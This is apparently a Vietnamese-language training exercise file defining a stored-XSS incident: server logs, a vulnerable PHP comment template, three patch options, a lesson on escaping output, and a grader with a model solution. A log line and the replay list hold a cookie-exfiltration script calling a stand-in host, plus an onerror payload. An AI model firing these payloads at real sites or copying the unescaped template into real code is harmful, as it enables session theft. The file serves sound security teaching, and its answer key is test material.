'use strict';
// Sự cố trên máy web-02: Người dùng bị đăng xuất hàng loạt.
// Tham số 1: dữ liệu sự cố (log, code, 3 bản vá, replay, bài học).
// Tham số 2: bộ chấm cho cấp độ Nâng cao (đề bài, gợi ý, grade, lời giải mẫu).
defineIncident({
  flow:{src:'user', dst:'browser'},
  id:'xss', topic:'inject', level:1, host:'web-02', sev:'SEV-2', title:'Người dùng bị đăng xuất hàng loạt',
  brief:'Nhiều người dùng báo mất phiên đăng nhập sau khi mở trang bài viết có bình luận. Log của web-02:',
  logAsk:'Bấm vào dòng log cho thấy dấu hiệu tấn công.',
  logs:[
    '11:40:02 POST /comment.php  body="Bài viết hay quá!"                              302',
    '11:40:09 POST /comment.php  body="<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>"  302',
    '11:40:15 GET  /post.php?id=77                                                     200',
    '11:40:31 POST /comment.php  body="Điều kiện x<y và y>z có đúng không?"            302',
    '11:41:03 GET  /post.php?id=77                                                     200',
    '11:42:10 POST /comment.php  body="Dùng <b> để in đậm được không?"                 302'],
  logAnswer:[1],
  logHint:{5:'Người này hỏi về thẻ <b>, thẻ này không chạy mã. Hãy tìm bình luận gửi dữ liệu ra ngoài.'},
  logOk:'Đúng. Bình luận chứa thẻ script gửi cookie sang máy chủ khác. Đây là stored XSS: mã độc được lưu lại và chạy với mọi người xem trang.',
  codeAsk:'Bấm vào dòng trong template đã in mã độc ra trang.',
  code:`<?php foreach ($comments as $c): ?>
  <div class="comment">
    <b><?= htmlspecialchars($c['author'], ENT_QUOTES, 'UTF-8') ?></b>
    <p><?= $c['body'] ?></p>
  </div>
<?php endforeach; ?>`,
  codeAnswer:[4],
  near:{3:'Dòng này đã escape đúng cách. Hãy so sánh nó với dòng bên dưới.'},
  codeOk:'Đúng. Nội dung bình luận được in thẳng ra HTML mà không escape, nên trình duyệt chạy nó như mã của trang.',
  patches:[
    {name:'Lọc thẻ script bằng biểu thức chính quy',
     code:`<p><?= preg_replace('/<script\\b[^>]*>.*?<\\/script>/is', '', $c['body']) ?></p>`,
     out:[['Thẻ script bị xoá',1],['onerror vẫn chạy JavaScript',0],['Trình duyệt coi "<y và y>" là thẻ, mất nội dung',0],['Hiển thị đúng',1]],
     verdict:'XSS không cần thẻ script. Thuộc tính sự kiện như onerror vẫn chạy được mã, nên lọc một loại thẻ là không đủ.'},
    {name:'Bỏ mọi thẻ HTML bằng strip_tags()',
     code:`<p><?= nl2br(strip_tags(trim((string)$c['body']))) ?></p>`,
     out:[['Thẻ script bị xoá',1],['Thẻ img bị xoá',1],['Hiển thị "Điều kiện xz có đúng không?", mất nội dung',0],['Hiển thị đúng',1]],
     verdict:'Chặn được tấn công nhưng làm hỏng dữ liệu: strip_tags() coi "<y và y>" là một thẻ và xoá mất phần nội dung hợp lệ.'},
    {name:'Escape nội dung lúc in ra trang', good:true,
     code:`<p><?= htmlspecialchars($c['body'], ENT_QUOTES, 'UTF-8') ?></p>`,
     out:[['Hiển thị dạng văn bản, không chạy',1],['Hiển thị dạng văn bản, không chạy',1],['Hiển thị đúng "x<y và y>z"',1],['Hiển thị đúng',1]],
     verdict:'Mọi ký tự đặc biệt được đổi thành thực thể HTML. Trình duyệt hiện chúng như văn bản và nội dung hợp lệ giữ nguyên.'}],
  replay:[['attack','<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>'],['attack','<img src=x onerror=alert(1)>'],['legit','Điều kiện x<y và y>z có đúng không?'],['legit','Bài viết hay quá!']],
  lesson:{title:'Cross-site scripting (stored XSS)',points:[
    'Nguyên nhân: dữ liệu của người dùng được in ra HTML mà không escape.',
    'Escape tại thời điểm xuất, theo đúng ngữ cảnh. Với nội dung HTML: htmlspecialchars($s, ENT_QUOTES, \'UTF-8\').',
    'Lọc hoặc xoá thẻ dễ bị vượt qua và dễ làm hỏng dữ liệu hợp lệ.',
    'Lớp phòng thủ bổ sung: cookie HttpOnly và Content-Security-Policy.']}
}, {
  task:'Sửa template để nội dung bình luận hiển thị như văn bản, không chạy như HTML. Bình luận hợp lệ phải giữ nguyên nội dung.',
  hints:['Dòng in tên tác giả đã làm đúng. Hãy áp dụng cùng cách đó cho nội dung bình luận.',
         'htmlspecialchars($c[\'body\'], ENT_QUOTES, \'UTF-8\') chuyển < > & và dấu nháy thành thực thể HTML.'],
  rows:[['Hiển thị dạng văn bản, không chạy','Script chạy, cookie bị gửi đi'],['Hiển thị dạng văn bản, không chạy','onerror chạy JavaScript'],['Hiển thị đúng "x<y và y>z"','Mất nội dung, hiển thị sai'],['Hiển thị đúng','Bình luận không còn hiển thị']],
  grade(c){
    const why = [], notes = [];
    const escd = t(c, /(htmlspecialchars|htmlentities)\s*\(\s*\$c\[['"]body['"]\]/);
    const strip = t(c, /strip_tags\s*\(/), raw = t(c, /<\?=\s*\$c\[['"]body['"]\]/);
    const out = t(c, /\$c\[['"]body['"]\]/);
    const blocked = escd || (strip && !raw);
    if (!blocked) why.push('Nội dung bình luận vẫn được in ra mà chưa escape. Lọc bằng str_replace hay preg_replace không chặn hết được các dạng payload.');
    if (strip) why.push('strip_tags() xoá luôn phần "<y và y>" trong bình luận hợp lệ. Hãy escape thay vì xoá.');
    if (!out) why.push('Template phải vẫn in ra $c[\'body\'].');
    if (escd && !t(c, /ENT_QUOTES/)) notes.push('Nên truyền thêm ENT_QUOTES và \'UTF-8\'. Mặc định của PHP 7.4 không escape dấu nháy đơn, sẽ thiếu an toàn nếu giá trị nằm trong thuộc tính HTML.');
    return {rows:[blocked, blocked, escd && !strip, out], why, notes};
  },
  sol:`<?php foreach ($comments as $c): ?>
  <div class="comment">
    <b><?= htmlspecialchars($c['author'], ENT_QUOTES, 'UTF-8') ?></b>
    <p><?= htmlspecialchars($c['body'], ENT_QUOTES, 'UTF-8') ?></p>
  </div>
<?php endforeach; ?>`
});
